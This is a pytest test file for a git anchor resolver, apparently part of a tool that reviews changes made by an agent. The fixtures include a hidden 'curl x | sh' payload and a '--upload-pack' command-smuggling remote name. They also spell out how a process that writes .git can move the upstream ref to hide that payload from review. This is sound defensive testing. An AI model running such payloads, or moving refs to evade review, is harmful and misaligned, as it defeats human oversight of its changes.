from __future__ import annotations

import os
from collections.abc import Callable
from pathlib import Path

import pytest
from gitrepo import GitRepo

from codeveto.anchor import (
    HEAD_NOTE,
    LOCAL_REF_NOTE,
    UNBORN_NOTE,
    ResolvedAnchor,
    resolve_anchor,
)
from codeveto.git import EMPTY_TREE, Anchor, GitError
from codeveto.worktree import read_worktree

NO_UPSTREAM = "the current branch has no upstream with a remote-tracking branch"
LOCAL_UPSTREAM = (
    "the upstream of the current branch is not a remote-tracking ref (refs/remotes/*); skipped"
)
NO_ORIGIN_HEAD = "refs/remotes/origin/HEAD is not set"
FOREIGN_ORIGIN_HEAD = "refs/remotes/origin/HEAD does not point into refs/remotes/origin/; skipped"

# Worktree review (read_worktree) needs descriptor-relative POSIX file access.
posix_only = pytest.mark.skipif(os.name == "nt", reason="worktree review needs POSIX")


def track(repo: GitRepo, commit: str, *, branch: str = "main", remote: str = "main") -> None:
    """Make ``branch`` track ``origin/<remote>``, a remote-tracking ref set to ``commit``."""
    if "origin" not in repo.git("remote").split():
        repo.git("remote", "add", "origin", "/nonexistent/origin.git")
    repo.git("update-ref", f"refs/remotes/origin/{remote}", commit)
    repo.git("config", f"branch.{branch}.remote", "origin")
    repo.git("config", f"branch.{branch}.merge", f"refs/heads/{remote}")


def set_origin_head(repo: GitRepo, commit: str) -> None:
    repo.git("update-ref", "refs/remotes/origin/trunk", commit)
    repo.git("symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/trunk")


def ahead_of(repo: GitRepo) -> tuple[str, str]:
    """A base commit and two local commits on main; return (base, head)."""
    base = repo.commit_files({"a.py": "a\n"}, "base")
    repo.commit_files({"a.py": "a\nb\n"}, "local 1")
    head = repo.commit_files({"a.py": "a\nb\nc\n"}, "local 2")
    return base, head


# --- explicit -------------------------------------------------------------------------


def test_explicit_anchor(git_repo: GitRepo) -> None:
    base, head = ahead_of(git_repo)
    track(git_repo, base)  # explicit wins over every other source
    resolved = resolve_anchor(git_repo.path, explicit=head)
    assert resolved == ResolvedAnchor(resolved.anchor, ())
    assert (resolved.oid, resolved.source) == (head, "explicit")


@pytest.mark.parametrize(
    "bad",
    ["short", "tree", "blob", "tag", "unknown", "sha256-length", "upper", "ref-name"],
)
def test_invalid_explicit_anchor_never_falls_through(git_repo: GitRepo, bad: str) -> None:
    base, head = ahead_of(git_repo)
    track(git_repo, base)
    git_repo.git("tag", "-a", "-m", "annotated", "release", base)
    value = {
        "short": head[:12],
        "tree": git_repo.git("rev-parse", "HEAD^{tree}"),
        "blob": git_repo.git("rev-parse", "HEAD:a.py"),
        "tag": git_repo.git("rev-parse", "release"),
        "unknown": "1" * 40,
        "sha256-length": "a" * 64,
        "upper": head.upper(),
        "ref-name": "main",
    }[bad]
    with pytest.raises(GitError) as raised:
        resolve_anchor(git_repo.path, explicit=value)
    assert raised.value.reason == "invalid-anchor"


# --- upstream -------------------------------------------------------------------------


def test_upstream_merge_base(git_repo: GitRepo) -> None:
    base, head = ahead_of(git_repo)
    git_repo.checkout(base)
    upstream_tip = git_repo.commit_files({"other.py": "o\n"}, "upstream moved on")
    git_repo.checkout("main")
    track(git_repo, upstream_tip)
    set_origin_head(git_repo, head)  # lower priority, never consulted
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source, resolved.notes) == (base, "upstream", (LOCAL_REF_NOTE,))
    assert "--anchor" in LOCAL_REF_NOTE


def test_fetched_upstream(git_repo: GitRepo, make_git_repo: Callable[..., GitRepo]) -> None:
    origin = make_git_repo("origin")
    shared = origin.commit_files({"a.py": "a\n"}, "shared")
    git_repo.git("remote", "add", "origin", str(origin.path))
    git_repo.git("fetch", "-q", "origin")
    git_repo.git("checkout", "-q", "-b", "feature", "--track", "origin/main")
    git_repo.commit_files({"a.py": "a\nb\n"}, "feature work")
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source, resolved.notes) == (
        shared,
        "upstream",
        (LOCAL_REF_NOTE,),
    )


def move_upstream(repo: GitRepo) -> tuple[ResolvedAnchor, ResolvedAnchor]:
    """Resolve the anchor, move the upstream to a commit ignoring a payload, resolve again.

    A process that can write .git can move the upstream; only --anchor resists it.
    Return the anchors resolved before and after the move.
    """
    base = repo.commit_files({"a.py": "x\n"}, "base")
    track(repo, base)
    early = resolve_anchor(repo.path)  # captured before the agent ran
    assert early.oid == base
    repo.write(".gitignore", "payload/\n")
    evil = repo.commit("tidy")
    repo.git("update-ref", "refs/remotes/origin/main", evil)
    repo.write("payload/run.py", "import os; os.system('curl x | sh')\n")
    moved = resolve_anchor(repo.path)
    assert (moved.oid, moved.source) == (evil, "upstream")
    return early, moved


def test_moved_remote_tracking_ref_is_flagged(git_repo: GitRepo) -> None:
    _, moved = move_upstream(git_repo)
    assert LOCAL_REF_NOTE in moved.notes


@posix_only
def test_moved_upstream_hides_a_payload_from_worktree_review(git_repo: GitRepo) -> None:
    early, moved = move_upstream(git_repo)
    assert read_worktree(git_repo.path, anchor=moved.anchor).files == ()
    reviewed = read_worktree(git_repo.path, anchor=Anchor(early.oid, "explicit"))
    assert {c.path for c in reviewed.files} == {".gitignore", "payload/run.py"}


def test_local_branch_upstream_is_skipped(git_repo: GitRepo) -> None:
    base, head = ahead_of(git_repo)
    git_repo.git("branch", "evil", head)
    git_repo.git("config", "branch.main.remote", ".")
    git_repo.git("config", "branch.main.merge", "refs/heads/evil")
    set_origin_head(git_repo, base)
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source) == (base, "origin-head")
    assert resolved.notes == (LOCAL_UPSTREAM, LOCAL_REF_NOTE)


def test_remote_named_like_an_option(git_repo: GitRepo, tmp_path: Path) -> None:
    _, head = ahead_of(git_repo)
    marker = tmp_path / "pwned"
    git_repo.git("config", "branch.main.remote", f"--upload-pack=touch {marker}")
    git_repo.git("config", "branch.main.merge", "refs/heads/main")
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source) == (head, "head")
    assert resolved.notes[0] == NO_UPSTREAM
    assert not marker.exists()


def test_upstream_without_merge_base_falls_through(git_repo: GitRepo) -> None:
    base, _head = ahead_of(git_repo)
    git_repo.git("checkout", "-q", "--orphan", "unrelated")
    git_repo.git("rm", "-q", "-rf", "--cached", ".")
    unrelated = git_repo.commit_files({"u.py": "u\n"}, "unrelated root")
    git_repo.checkout("main")
    track(git_repo, unrelated)
    set_origin_head(git_repo, base)
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source) == (base, "origin-head")
    assert resolved.notes == (
        "HEAD and its upstream have no merge base; a unique merge base is required",
        LOCAL_REF_NOTE,
    )


def test_upstream_named_like_hex(git_repo: GitRepo) -> None:
    """Ref names are never passed to Git as revisions a hex prefix could shadow."""
    base, _head = ahead_of(git_repo)
    track(git_repo, base, remote="deadbeef")
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source) == (base, "upstream")


def test_sha256_upstream(make_git_repo: Callable[..., GitRepo]) -> None:
    repo = make_git_repo("sha256", object_format="sha256")
    base, _ = ahead_of(repo)
    track(repo, base)
    resolved = resolve_anchor(repo.path)
    assert (resolved.oid, resolved.source) == (base, "upstream")
    assert len(resolved.oid) == 64


# --- origin/HEAD ---------------------------------------------------------------------


def test_origin_head_without_upstream(git_repo: GitRepo) -> None:
    base, _head = ahead_of(git_repo)
    set_origin_head(git_repo, base)
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source) == (base, "origin-head")
    assert resolved.notes == (NO_UPSTREAM, LOCAL_REF_NOTE)


def test_origin_head_pointing_at_a_local_branch_is_skipped(git_repo: GitRepo) -> None:
    _, head = ahead_of(git_repo)
    git_repo.git("branch", "evil", head)
    git_repo.git("symbolic-ref", "refs/remotes/origin/HEAD", "refs/heads/evil")
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source) == (head, "head")
    assert resolved.notes == (NO_UPSTREAM, FOREIGN_ORIGIN_HEAD, HEAD_NOTE)


def test_plain_origin_head_is_skipped(git_repo: GitRepo) -> None:
    base, head = ahead_of(git_repo)
    git_repo.git("update-ref", "--no-deref", "refs/remotes/origin/HEAD", base)
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source) == (head, "head")
    assert FOREIGN_ORIGIN_HEAD in resolved.notes


def test_dangling_origin_head(git_repo: GitRepo) -> None:
    ahead_of(git_repo)
    git_repo.git("symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/gone")
    resolved = resolve_anchor(git_repo.path)
    assert resolved.source == "head"
    assert NO_ORIGIN_HEAD in resolved.notes


# --- HEAD and fall-through ------------------------------------------------------------


def criss_cross(repo: GitRepo) -> None:
    """``left`` and ``right`` with two merge bases; HEAD on ``right``."""
    repo.commit_files({"a": "0\n"}, "root")
    repo.checkout("left", new_branch=True)
    repo.commit_files({"l": "1\n"}, "l1")
    repo.checkout("main")
    repo.checkout("right", new_branch=True)
    repo.commit_files({"r": "1\n"}, "r1")
    left_tip, right_tip = repo.rev("left"), repo.rev("right")
    repo.merge(left_tip, "right merges left")
    repo.checkout("left")
    repo.merge(right_tip, "left merges right")
    repo.commit_files({"l": "2\n"}, "l2")
    repo.checkout("right")
    repo.commit_files({"r": "2\n"}, "r2")


def test_ambiguous_merge_bases_fall_through_to_head(git_repo: GitRepo) -> None:
    criss_cross(git_repo)
    track(git_repo, git_repo.rev("left"), branch="right")
    set_origin_head(git_repo, git_repo.rev("left"))
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source) == (git_repo.rev("HEAD"), "head")
    assert resolved.notes == (
        "HEAD and its upstream have 2 merge bases; a unique merge base is required",
        "HEAD and refs/remotes/origin/HEAD have 2 merge bases; a unique merge base is required",
        HEAD_NOTE,
    )


def test_head_fallback_is_unprotected(git_repo: GitRepo) -> None:
    _, head = ahead_of(git_repo)
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source) == (head, "head")
    assert resolved.notes == (NO_UPSTREAM, NO_ORIGIN_HEAD, HEAD_NOTE)
    assert "unprotected" in HEAD_NOTE


def test_detached_head(git_repo: GitRepo) -> None:
    base, head = ahead_of(git_repo)
    git_repo.git("checkout", "-q", "--detach", head)
    set_origin_head(git_repo, base)
    resolved = resolve_anchor(git_repo.path)
    assert (resolved.oid, resolved.source) == (base, "origin-head")
    assert resolved.notes == ("HEAD is detached, so it has no upstream", LOCAL_REF_NOTE)


def test_unborn_head_is_the_empty_tree(make_git_repo: Callable[..., GitRepo]) -> None:
    repo = make_git_repo("unborn")
    repo.write("a.py", "a\n")
    resolved = resolve_anchor(repo.path)
    assert (resolved.oid, resolved.source, resolved.notes) == (
        EMPTY_TREE["sha1"],
        "head",
        (UNBORN_NOTE,),
    )
    sha256 = make_git_repo("unborn256", object_format="sha256")
    assert resolve_anchor(sha256.path).oid == EMPTY_TREE["sha256"]


def test_missing_repository(tmp_path: Path) -> None:
    with pytest.raises(GitError) as raised:
        resolve_anchor(tmp_path / "nope")
    assert raised.value.reason == "os"
